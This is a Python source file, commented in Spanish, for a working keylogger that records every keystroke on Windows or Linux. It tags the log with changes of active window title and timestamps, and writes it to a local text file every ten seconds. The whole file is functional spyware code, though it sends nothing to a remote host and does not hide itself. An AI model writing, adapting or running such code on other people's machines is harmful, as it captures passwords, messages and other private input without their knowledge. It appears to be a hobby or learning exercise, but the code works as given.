import pynput.keyboard
import threading
import time
import os
import platform
from datetime import datetime

if platform.system() == "Windows":
    import win32gui
elif platform.system() == "Linux":
    from Xlib import X, display

class Keylogger:
    def __init__(self, timeInterval):
        self.log = ""
        self.interval = timeInterval
        self.last_window = None
        self.running = True
        self.initialTime = time.time()

    def format_time(self, seconds):
        """Convierte segundos en formato hh:mm:ss"""
        hours = int(seconds // 3600)
        minutes = int((seconds % 3600) // 60)
        seconds = int(seconds % 60)
        return f"{hours:02}:{minutes:02}:{seconds:02}"

    def append_to_log(self, string):

        # formatted_current_time = self.format_time(current_time - self.initialTime)
        # print(f"Hora formateada actual: {formatted_current_time}")

        self.log += string

    def process_key_press(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == key.space:
                current_key = " "
            else:
                current_key = f"\n     [{str(key)}]\n"
        self.append_to_log(current_key)

    def get_active_window(self):
        """Detecta la ventana activa según el sistema operativo"""
        system = platform.system()
        if system == "Windows":
            return self.get_active_window_windows()
        elif system == "Linux":
            return self.get_active_window_linux()
        else:
            return "Sistema no soportado"

    def get_active_window_windows(self):
        """Obtiene la ventana activa en Windows"""
        try:
            hwnd = win32gui.GetForegroundWindow()
            window_title = win32gui.GetWindowText(hwnd)
            return window_title
        except Exception:
            return "Ventana desconocida"

    def get_active_window_linux(self):
        """Obtiene la ventana activa en Linux"""
        try:
            disp = display.Display()
            root = disp.screen().root
            window_id = root.get_full_property(
                disp.intern_atom('_NET_ACTIVE_WINDOW'), X.AnyPropertyType
            ).value[0]
            window = disp.create_resource_object('window', window_id)
            window_name = window.get_full_property(
                disp.intern_atom('_NET_WM_NAME'), 0
            ).value
            return window_name.decode("utf-8") if isinstance(window_name, bytes) else window_name
        except Exception:
            return "Ventana desconocida"

    def monitor_window_changes(self):
        """Monitorea continuamente los cambios de ventana activa"""
        while self.running:
            current_window = self.get_active_window()
            if current_window != self.last_window:
                self.append_to_log(f"\n     [Cambio de ventana: {current_window}]\n")
                self.last_window = current_window
            time.sleep(0.1)  # Intervalo corto para chequeo continuo

    def report(self):
        """Reporta el log en intervalos regulares"""
        current_time = time.time()
        elapsed_time = current_time - self.initialTime

        if int(elapsed_time) % 5 == 0:
            formatted_time = self.format_time(elapsed_time)
            print(f"Tiempo transcurrido: {formatted_time}")
            self.log += f"\n[Time: {formatted_time}]\n"

        with open("mi_archivo.txt", "a") as archivo:
            archivo.write(self.log + "\n    ")
        print(self.log)
        self.log = ""

        if self.running:
            timer = threading.Timer(self.interval, self.report)
            timer.start()

    def start(self):
        """Inicia el keylogger"""
        self.last_window = self.get_active_window()

        # Hilo para detectar cambios de ventana activa
        window_thread = threading.Thread(target=self.monitor_window_changes)
        window_thread.daemon = True
        window_thread.start()

        # Escucha de teclado
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

    def stop(self):
        """Detiene el keylogger"""
        self.running = False

if __name__ == "__main__":
    keylogger = Keylogger(timeInterval=10)  # Intervalo de reporte de 10 segundos
    try:
        keylogger.start()
    except KeyboardInterrupt:
        keylogger.stop()
        print("Keylogger detenido.")
